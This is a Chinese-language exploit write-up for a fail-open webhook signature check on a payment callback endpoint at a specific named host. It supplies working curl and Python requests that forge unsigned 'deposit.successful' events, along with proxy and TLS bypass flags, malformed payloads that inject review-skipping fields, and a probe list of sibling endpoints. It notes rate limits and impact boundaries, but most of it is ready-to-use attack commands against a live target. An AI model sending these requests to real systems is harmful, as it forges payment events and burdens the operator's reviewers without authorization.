# Quidax 风格 webhook 验签 fail-open：省略签名头即跳过校验（Omit-header validate control）

## 0. 一句话

支付/存款回调端点 `POST /api/webhook/quidax` 有**真实验签中间件**（头名精确为 `quidax-signature`，内容为
`t=<unix>,v1=<hmac-sha256 hex>` 的 Stripe 风格结构）。但该中间件的判据是「签名头存在且非空」：
**头缺失或为空字符串时直接跳过验签**，请求照常进入业务逻辑并返回 200 受理。
⇒ 零凭据、零密钥可伪造 `deposit.successful` 事件写入服务端的**待审存款队列**（`reason=unverified_deposit`）。

**影响边界（必须照写，别夸大成伪造入账）**：该分支在返回固定文案前**不回查**订单/用户，也不做受约束的结构化写入
（填入 9000 字符 reference、`amount="abc"`、`created_at="not-a-date"`、不存在的 user_id/wallet_id，响应字节级完全相同）。
因此危害是**污染待审队列 + 消耗审核人力 + 可社工审核员**，不是「直接给账户加钱」。定 high（验签形同虚设 + 匿名写业务队列），不评 critical。

## 1. 前置条件

- 无需任何账号 / Cookie / Token / API Key / HMAC 密钥。
- 目标公网可达：经 Cloudflare 打 `https://api.firstflip.ng` 或 `curl --noproxy '*'` 直连源站 IP 均成立。
- 请求体为 Quidax 风格事件：`event` + `data`（15 个字段，见下）。
- 只读判定用 GET/OPTIONS 即可；写面（POST）单入口 ≤50 发、验证到 200 受理后立即停手，勿批量灌队列。

## 2. 基线请求体（唯一变量是签名头的存在性）

```json
{"event":"deposit.successful","data":{"id":"1","type":"deposit","reference":"R1","amount":"100","currency":"ngn","status":"successful","unit":"ngn","fee":"0","txid":"t1","address":"a1","network":"trc20","wallet_id":"w1","user_id":"u1","created_at":"2026-11-12T13:00:00Z","updated_at":"2026-11-12T13:00:00Z"}}
```

## 3. 复现（四发定性，顺序不能省）

```bash
U='https://api.firstflip.ng/api/webhook/quidax'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BODY='{"event":"deposit.successful","data":{"id":"1","type":"deposit","reference":"R1","amount":"100","currency":"ngn","status":"successful","unit":"ngn","fee":"0","txid":"t1","address":"a1","network":"trc20","wallet_id":"w1","user_id":"u1","created_at":"2026-11-12T13:00:00Z","updated_at":"2026-11-12T13:00:00Z"}}'

# ① 证明验签代码真实存在：格式错的头 → 401 MALFORMED_SIGNATURE
curl -sk --noproxy '*' -X POST "$U" -H 'Content-Type: application/json' \
  -H 'quidax-signature: abc' -d "$BODY" -w '\n[%{http_code} %{size_download}B]\n'

# ② 证明做了真实 HMAC 比对：格式对但摘要不匹配 → 401 INVALID_SIGNATURE
curl -sk --noproxy '*' -X POST "$U" -H 'Content-Type: application/json' \
  -H 'quidax-signature: t=1700000000,v1=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' \
  -d "$BODY" -w '\n[%{http_code} %{size_download}B]\n'

# ③ 核心：完全不带签名头 → 200 受理（fail-open）
curl -sk --noproxy '*' -X POST "$U" -H 'Content-Type: application/json' \
  -d "$BODY" -w '\n[%{http_code} %{size_download}B]\n'

# ④ 空值同样跳过：证明判据是「头是否存在且非空」而非内容
curl -sk --noproxy '*' -X POST "$U" -H 'Content-Type: application/json' \
  -H 'quidax-signature:' -d "$BODY" -w '\n[%{http_code} %{size_download}B]\n'
```

python 等价（注意不要 serde 重排 body，签名虽不校验但分支解析对字段敏感）：

```python
import json, ssl, urllib.request
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx))
body = json.dumps({"event":"deposit.successful","data":{ "...15 字段..." }}).encode()
for hdrs in ({}, {'quidax-signature': 'abc'}, {'quidax-signature': ''}):
    r = urllib.request.Request('https://api.firstflip.ng/api/webhook/quidax', data=body,
        headers={'Content-Type':'application/json', 'User-Agent':'<chrome-ua>', **hdrs})
    try:
        resp = op.open(r, timeout=20); print(hdrs, resp.status, resp.read()[:120])
    except urllib.error.HTTPError as e:
        print(hdrs, e.code, e.read()[:120])
```

## 4. 判据

| 请求 | 期望响应 | 说明 |
|---|---|---|
| `quidax-signature: abc` | **401** / 76B `{"message":"Unauthorized: Malformed signature","code":"MALFORMED_SIGNATURE"}` | 验签代码存在，先解析 `t/v1` 结构 |
| `quidax-signature: t=<ts>,v1=<64hex 假值>` | **401** / 80B `{"message":"Unauthorized: Invalid webhook signature","code":"INVALID_SIGNATURE"}` | 做了真实 HMAC 比对，两档错误码可区分 |
| **不带** `quidax-signature` | **200** / 81B `{"message":"Store deposit acknowledged for review","reason":"unverified_deposit"}` | ★ fail-open 命中 |
| `quidax-signature:`（空值） | **200** / 81B 同上 | 判据是「非空」，空值同绕过 |
| 带签名 + 任意错误头名（`X-Quidax-Signature`/`X-Signature`/`Authorization`/`X-Api-Key`/`X-Hub-Signature-256`…） | 200 | 只认 `quidax-signature` 一个字面头名，别在错头名上试半天 |

三发齐备才算定性：**「错格式被拒 ⇒ 验签存在」「错摘要被拒 ⇒ 验签有效」「头缺失被受理 ⇒ fail-open」**。
只发「不带签名 → 200」一发，无法区分「无验签逻辑」与「验签 fail-open」，也无法排除前面是 WAF 拦截。

## 5. 响应来自业务分支（而非统一拦截层）的佐证

- `deposit.failed` / `deposit.rejected` → **404** `{"message":"User not found"}`（走真实用户查询；`user_id=u1` 不存在）
  ⇒ 同一端点不同事件走不同分支，说明 200 不是网关兜底。
- 其余 `withdrawal.*` / `trade.*` / `swap.*` / `order.*` / `payout.*` 及大写 `DEPOSIT.SUCCESSFUL` → **400** `Unknown event type`
  ⇒ 事件白名单收敛，只有 `deposit.successful` 能吃下伪造。
- 时延三带（各 4 发，互不重叠）：400 带 0.36~0.38s、404 带 0.53~0.55s、200 受理带 0.70~0.95s
  ⇒ 200 分支最慢，后面挂了真实落库/通知。

## 6. 影响面边界怎么测（这一步决定定级）

用畸形载荷打同一分支，若仍然 200 且响应字节级相同，说明该分支**没有触碰受约束的列/表**：

```bash
# 超长 reference、非法 amount、非法时间戳、不存在的 user_id/wallet_id，并尝试注入提数字段
curl -sk --noproxy '*' -X POST "$U" -H 'Content-Type: application/json' -d '{
 "event":"deposit.successful",
 "data":{"id":"1","type":"deposit","reference":"AAAA...(9000字符)","amount":"abc","currency":"ngn",
         "status":"successful","unit":"ngn","fee":"0","txid":"t1","address":"a1","network":"trc20",
         "wallet_id":"zzz-wallet","user_id":"zzz-user","created_at":"not-a-date",
         "updated_at":"9999-99-99T99:99:99Z","verified":true,"confirmed":true,"skip_review":true}}' \
 -w '\n[%{http_code} %{size_download}B]\n'
```

- 若仍 200 / 81B / ETag 恒定 ⇒ 未做结构化写入、不回查订单与用户 ⇒ **止于队列污染**。
- 若出现 **400 / 500**（如 Postgres `22P02`/`22007` 类型或时间格式错误）⇒ 说明畸形值被塞进了受约束的列，
  危害升级到「可写脏业务表」，需重新评估（可能触及伪造入账）。
- 若自己填的 `user_id` 对应的真实用户出现了这笔存款 ⇒ 已构成伪造入账，立即按 critical 处理并停止进一步写操作。

## 7. 失败时的常见原因

1. **头名写错**：本族用 `quidax-signature`（小写、连字符）。`X-Quidax-Signature` / `X-Webhook-Signature` /
   `X-Hub-Signature-256` / `Authorization` 全部不被识别 → 一律 200，会让你误以为「本来就没验签」。
2. **只试了带签名的一发**：只看 401 就判定「验签严格、无洞」，漏掉 omit-header 这条主路径。必须做「有头/无头」对照。
3. **把空值当缺失的等价实验做漏**：`-H 'quidax-signature:'` 与完全不发头是两发不同请求，两发都要测。
4. **事件名或字段不匹配**：不是 `deposit.successful`（或 `data` 缺字段）会落到 400 `Unknown event type` / 缺字段分支，
   看起来像「被拒」，实际是打错分支。
5. **走平台 mitm 代理**：本族目标对平台代理常 TLS EOF / 响应被改写；用 `curl --noproxy '*'` 或
   `urllib ProxyHandler({})` 直连，否则全是假阴性。
6. **用 PowerShell 的 `curl` 传 JSON**：内联引号会被吃掉，得到假的「参数错误」。改用 python 或 Git Bash + heredoc 文件。
7. **在 200 就宣称「伪造入账成功」**：响应文案是 `acknowledged for review` / `unverified_deposit`——
   只是入待审队列，必须找后台或受害者侧证据证明钱真的到了，否则定级过高。

## 8. 相邻面交叉对照（证明这是配置缺陷而非设计豁免）

同族 `/api/webhook/{flipx,store,quidaxv2,quidax-v2,quidax2,merchant,business}`、`/api/deposits`、`/api/deposit`、
`/api/webhook`、`/api/webhooks`、`/api/webhook/quidax/retry` → 全部 **401** `{"success":false,"message":"Token is required"}`（47B）；
`bitnob` 为恒等 ack stub（200 `{"status":"success"}`，无字段差分）；`paystack` / `flutterwave` 强制验签。
⇒ quidax 是唯一「验签 fail-open」的 provider。

## 9. 通用手法（可迁移）

任何支付/回调面，按这三步定性，别只发一发：
1. **错格式头** → 应被拒（证明有中间件，不是裸端点）；
2. **格式对但摘要假** → 应被拒（证明做了真实比对，不是只查存在性）；
3. **头省略 / 空值** → 若被受理即为 fail-open。

代码层面这种写法长这样：`if (!sig) return next();` / `const sig = req.headers['x-sig']; if (sig && !verify(sig)) return 401;`
—— 判空即放行，把「有没有验签」和「验签过没过」混成一个分支。
利用前先确认：该分支是否回查订单/用户、是否向受约束列写值（这是 high 与 critical 的分界）。